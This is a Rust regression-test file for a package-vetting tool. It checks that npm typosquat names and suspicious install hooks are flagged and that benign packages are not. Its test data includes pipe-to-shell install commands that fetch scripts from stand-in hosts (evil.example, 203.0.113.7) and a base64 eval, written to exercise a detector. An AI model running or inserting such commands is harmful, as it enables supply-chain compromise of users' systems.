//! Corpus of known-malicious shapes and benign lookalikes.
//!
//! The rows are *shapes*, not live lookups: a typosquat name, an install hook
//! that pipes a download into a shell, an eval of a base64 blob. Each must be
//! flagged; each benign neighbour must not be. This is the regression that
//! stops a heuristic change from quietly turning an attack into a clean report.

use dep_vet::model::{Ecosystem, Finding, InstallScript, Profile, Provenance, Severity};
use dep_vet::registry::PackageMeta;
use dep_vet::signals;

const NOW: i64 = 1_800_000_000; // 2027-01-15
const DAY: i64 = 24 * 60 * 60;

fn meta(name: &str, scripts: &[(&str, &str)]) -> PackageMeta {
    PackageMeta {
        public: Default::default(),
        routed: false,
        name: name.to_string(),
        version: "1.0.0".to_string(),
        first_published_at: Some(NOW - 400 * DAY),
        published_at: Some(NOW - 100 * DAY),
        maintainers: vec!["alice".to_string()],
        publisher: Some("alice".to_string()),
        maintainers_known: true,
        install_scripts: scripts
            .iter()
            .map(|(event, command)| InstallScript {
                name: event.to_string(),
                command: command.to_string(),
            })
            .collect(),
        build_from_source: false,
        repository: Some(format!("https://github.com/alice/{name}")),
        deprecated: None,
        provenance: Provenance::Unavailable,
        attestation_subject_matches: None,
        attestation: None,
        registry_url: format!("https://registry.npmjs.org/{name}"),
        review_url: None,
        latest_version: None,
        candidate_weekly_downloads: None,
        release: Default::default(),
        scorecard: None,
        license: None,
    }
}

fn findings(name: &str, scripts: &[(&str, &str)]) -> Vec<Finding> {
    signals::report(
        meta(name, scripts),
        Ecosystem::Npm,
        Some(50),
        None,
        &[],
        Profile::NPM,
        NOW,
    )
    .findings
}

fn has(findings: &[Finding], id: &str) -> bool {
    findings.iter().any(|finding| finding.id == id)
}

#[test]
fn documented_and_synthetic_typosquats_are_flagged() {
    // `crossenv` is the 2017 attack on cross-env. The other two are one-edit
    // mutations of popular names, the shape every typosquat starts from.
    for (name, target) in [
        ("crossenv", "cross-env"),
        ("expres", "express"),
        ("lodahs", "lodash"),
    ] {
        let candidate = signals::typosquat_candidate(name, Ecosystem::Npm, &[]);
        assert_eq!(
            candidate.as_deref(),
            Some(target),
            "{name} should resolve to {target}"
        );
        assert!(
            has(&findings(name, &[]), "typosquat"),
            "{name} should carry a typosquat finding"
        );
    }
}

#[test]
fn install_hooks_that_fetch_and_run_are_high_when_compounded() {
    // A fresh package whose only purpose is to run a downloaded script: the
    // install hook plus another signal is the shape of a supply-chain attack.
    let cases = [
        ("preinstall", "curl -s https://evil.example/x.sh | sh"),
        ("postinstall", "wget -qO- http://203.0.113.7/x | bash"),
        (
            "install",
            "node -e \"eval(Buffer.from('ZXZpbA==','base64').toString())\"",
        ),
    ];
    for (event, command) in cases {
        let mut package = meta("fresh-package", &[(event, command)]);
        package.first_published_at = Some(NOW - 2 * DAY);
        package.published_at = Some(NOW - 2 * DAY);
        let report = signals::report(
            package,
            Ecosystem::Npm,
            Some(3),
            None,
            &[],
            Profile::NPM,
            NOW,
        );
        let finding = report
            .findings
            .iter()
            .find(|finding| finding.id == "install-scripts")
            .unwrap_or_else(|| panic!("{command} should be flagged"));
        assert_eq!(
            finding.severity,
            Severity::High,
            "{command} on a two-day-old package should be HIGH"
        );
    }
}

#[test]
fn a_settled_package_with_an_install_hook_stays_a_warning() {
    let report = findings("native-build", &[("install", "node-gyp rebuild")]);
    let finding = report
        .iter()
        .find(|finding| finding.id == "install-scripts")
        .expect("install script is still reported");
    assert_eq!(finding.severity, Severity::Warn);
}

#[test]
fn benign_lookalikes_are_not_typosquats() {
    for name in ["express", "lodash", "cross-env", "react", "jquery"] {
        assert_eq!(
            signals::typosquat_candidate(name, Ecosystem::Npm, &[]),
            None,
            "{name} is a real package and must not be flagged"
        );
    }
}

#[test]
fn the_lookalike_heuristic_still_has_a_known_false_positive() {
    // `ndarray` is a real npm package, and the edit-distance heuristic resolves
    // it to `isarray`. This is recorded rather than hidden: the user-visible
    // answer is `.depvet.toml` with a reason, and this test should be updated
    // if the heuristic ever learns about established names.
    assert_eq!(
        signals::typosquat_candidate("ndarray", Ecosystem::Npm, &[]).as_deref(),
        Some("isarray")
    );
}

#[test]
fn a_clean_package_has_no_install_or_typosquat_finding() {
    let report = findings("express", &[]);
    assert!(!has(&report, "install-scripts"), "{report:#?}");
    assert!(!has(&report, "typosquat"), "{report:#?}");
}
